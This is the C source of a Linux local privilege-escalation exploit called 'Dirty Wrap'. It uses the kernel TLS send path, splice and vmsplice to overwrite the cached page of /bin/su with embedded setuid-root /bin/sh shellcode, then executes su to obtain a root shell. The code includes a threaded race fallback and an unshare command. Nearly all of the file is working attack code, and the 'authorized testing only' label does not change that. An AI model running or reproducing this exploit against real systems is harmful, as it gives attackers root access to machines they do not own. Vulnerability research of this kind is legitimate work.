/*
 * SPDX-License-Identifier: MIT
 *
 * Dirty Wrap - C port of DirtyWrap.py.
 *
 * Page-cache overwrite primitive for the Linux kTLS send path. For authorized
 * testing only.
 */

#define _GNU_SOURCE

#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <netinet/in.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/types.h>
#include <sys/uio.h>
#include <unistd.h>

#ifndef SOL_TCP
#define SOL_TCP 6
#endif
#ifndef TCP_ULP
#define TCP_ULP 31
#endif
#ifndef SOL_TLS
#define SOL_TLS 282
#endif
#ifndef TLS_TX
#define TLS_TX 1
#endif
#ifndef MSG_MORE
#define MSG_MORE 0x8000
#endif
#ifndef MSG_DONTWAIT
#define MSG_DONTWAIT 0x40
#endif
#ifndef SPLICE_F_MORE
#define SPLICE_F_MORE 4
#endif

#define TARGET "/bin/su"

static const unsigned char payload[] = {
    0x31, 0xff,             /* xor edi, edi */
    0x6a, 0x69,             /* push 0x69 */
    0x58,                   /* pop rax (__NR_setuid) */
    0x0f, 0x05,             /* syscall */
    0x31, 0xd2,             /* xor edx, edx */
    0x52,                   /* push rdx */
    0x48, 0xb8, 0x2f, 0x62, 0x69, 0x6e, 0x2f, 0x73, 0x68, 0x00,
                            /* movabs rax, "/bin/sh\0" */
    0x50,                   /* push rax */
    0x48, 0x89, 0xe7,       /* mov rdi, rsp */
    0x52,                   /* push rdx (argv NULL) */
    0x57,                   /* push rdi (argv[0]) */
    0x48, 0x89, 0xe6,       /* mov rsi, rsp */
    0x6a, 0x3b,             /* push 0x3b */
    0x58,                   /* pop rax (__NR_execve) */
    0x0f, 0x05,             /* syscall */
};

#define PAYLOAD_LEN (sizeof(payload))
#define PAGE_SIZE 4096

/* TLS 1.2, TLS_CIPHER_AES_GCM_128, all-zero iv/key/salt/seq. */
static const unsigned char tls_crypto_info[40] = {
    0x03, 0x03, 0x33,
};

static const char fill_bytes[16] = "CCCCCCCCCCCCCCCC";

static int g_sock = -1;
static unsigned char g_race_payload[16];
static size_t g_race_payload_len;
static atomic_int g_race_step = 0;

static unsigned char g_gadget_buf[4096];
static unsigned char g_drain_buf[1 << 20];

static void die(const char *what)
{
    fprintf(stderr, "DirtyWrap: %s: %s\n", what, strerror(errno));
    exit(EXIT_FAILURE);
}

static int send_all(int fd, const void *buf, size_t len, int flags)
{
    const unsigned char *p = buf;

    while (len > 0) {
        ssize_t n = send(fd, p, len, flags);
        if (n < 0) {
            if (errno == EINTR)
                continue;
            return -1;
        }
        if (n == 0) {
            errno = EPIPE;
            return -1;
        }
        p += n;
        len -= (size_t)n;
    }
    return 0;
}

static void *race_sender(void *arg)
{
    (void)arg;

    for (;;) {
        int step = atomic_load_explicit(&g_race_step, memory_order_acquire);

        if (step == 1) {
            if (send_all(g_sock, g_race_payload, 1, MSG_MORE) < 0)
                die("race send single byte");
            atomic_store_explicit(&g_race_step, 2, memory_order_release);
        } else if (step == 3) {
            if (send_all(g_sock, g_race_payload, g_race_payload_len,
                         MSG_MORE) < 0)
                die("race send payload");
            atomic_store_explicit(&g_race_step, 4, memory_order_release);
        } else {
            sched_yield();
        }
    }

    return NULL;
}

static int first_wrong_byte(int target, off_t entry_off)
{
    unsigned char cur[PAYLOAD_LEN];
    ssize_t got = pread(target, cur, sizeof(cur), entry_off);

    if (got < 0)
        die("pread target");
    if ((size_t)got != sizeof(cur)) {
        fprintf(stderr, "DirtyWrap: short read from " TARGET "\n");
        exit(EXIT_FAILURE);
    }

    for (size_t i = 0; i < PAYLOAD_LEN; i++) {
        if (cur[i] != payload[i])
            return (int)i;
    }
    return -1;
}

int main(void)
{
    int target;
    unsigned char elf_entry[8];
    uint64_t entry_off = 0;
    int sock;
    int pipefd[2];
    int sp[2];
    struct sockaddr_in addr;
    socklen_t addr_len;
    struct iovec gadget_iov;
    pthread_t thread;

    signal(SIGPIPE, SIG_IGN);

    target = open(TARGET, O_RDONLY);
    if (target < 0)
        die("open " TARGET);

    if (pread(target, elf_entry, sizeof(elf_entry), 24) !=
        (ssize_t)sizeof(elf_entry))
        die("pread ELF entry");

    for (int i = 0; i < 8; i++)
        entry_off |= (uint64_t)elf_entry[i] << (8 * i);

    sock = socket(AF_INET, SOCK_STREAM, 0);
    if (sock < 0)
        die("socket");

    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_addr.s_addr = htonl(INADDR_ANY);
    addr.sin_port = 0;

    if (bind(sock, (struct sockaddr *)&addr, sizeof(addr)) < 0)
        die("bind");
    addr_len = sizeof(addr);
    if (getsockname(sock, (struct sockaddr *)&addr, &addr_len) < 0)
        die("getsockname");
    if (connect(sock, (struct sockaddr *)&addr, addr_len) < 0)
        die("connect");

    if (system("aa-exec -p rpm unshare -Urn ip l a x type bond 2>/dev/null"
               " || unshare -Urn ip l a x type bond 2>/dev/null") < 0)
        die("system");

    if (setsockopt(sock, SOL_TCP, TCP_ULP, "tls", 3) < 0)
        die("setsockopt(TCP_ULP)");
    if (setsockopt(sock, SOL_TLS, TLS_TX, tls_crypto_info,
                   sizeof(tls_crypto_info)) < 0)
        die("setsockopt(TLS_TX)");

    if (pipe(pipefd) < 0)
        die("pipe");
    if (socketpair(AF_UNIX, SOCK_STREAM, 0, sp) < 0)
        die("socketpair");

    gadget_iov.iov_base = g_gadget_buf;
    gadget_iov.iov_len = 1;

    g_sock = sock;
    {
        int err = pthread_create(&thread, NULL, race_sender, NULL);
        if (err != 0) {
            errno = err;
            die("pthread_create");
        }
    }
    pthread_detach(thread);

    int deterministic = 1;
    int pos = first_wrong_byte(target, (off_t)entry_off);

    while (pos >= 0) {
        size_t n = PAYLOAD_LEN - (size_t)pos;
        size_t page_left =
            PAGE_SIZE - (size_t)((entry_off + (uint64_t)pos) % PAGE_SIZE);

        if (n > page_left)
            n = page_left;

        if (deterministic) {
            (void)lseek(target, (off_t)(entry_off + (uint64_t)pos), SEEK_SET);
            (void)splice(target, NULL, pipefd[1], NULL, n, 0);
            (void)splice(pipefd[0], NULL, sock, NULL, n, SPLICE_F_MORE);
            if (send_all(sp[0], fill_bytes, 16, 0) < 0)
                die("send sp[0]");
            (void)splice(sp[1], NULL, pipefd[1], NULL, 16, 0);
            (void)splice(pipefd[0], NULL, sock, NULL, 16, SPLICE_F_MORE);
            if (send_all(sock, payload + pos, n, MSG_MORE) < 0)
                die("send payload");
        } else {
            size_t filler;

            if (n > 15)
                n = 15;
            filler = 16 - n;

            g_race_payload[0] = 0x90;
            memcpy(g_race_payload + 1, payload + pos, n);
            g_race_payload_len = n + 1;
            atomic_store_explicit(&g_race_step, 1, memory_order_release);

            while (atomic_load_explicit(&g_race_step,
                                        memory_order_acquire) != 2)
                sched_yield();

            if (send_all(sp[0], fill_bytes, filler, 0) < 0)
                die("send sp[0]");
            (void)lseek(target, (off_t)(entry_off + (uint64_t)pos), SEEK_SET);
            (void)splice(target, NULL, pipefd[1], NULL, n, 0);
            (void)splice(sp[1], NULL, pipefd[1], NULL, filler, 0);
            (void)vmsplice(pipefd[1], &gadget_iov, 1, 0);
            atomic_store_explicit(&g_race_step, 3, memory_order_release);

            (void)splice(pipefd[0], NULL, sock, NULL, n + filler + 1, 0);

            while (atomic_load_explicit(&g_race_step,
                                        memory_order_acquire) != 4)
                sched_yield();
            atomic_store_explicit(&g_race_step, 0, memory_order_release);
        }

        if (send_all(sock, "Z", 1, 0) < 0)
            die("flush record");
        (void)recv(sock, g_drain_buf, sizeof(g_drain_buf), MSG_DONTWAIT);

        int next = first_wrong_byte(target, (off_t)entry_off);
        if (deterministic && next == pos)
            deterministic = 0;
        pos = next;
    }

    execl(TARGET, TARGET, (char *)NULL);
    die("execl " TARGET);
}
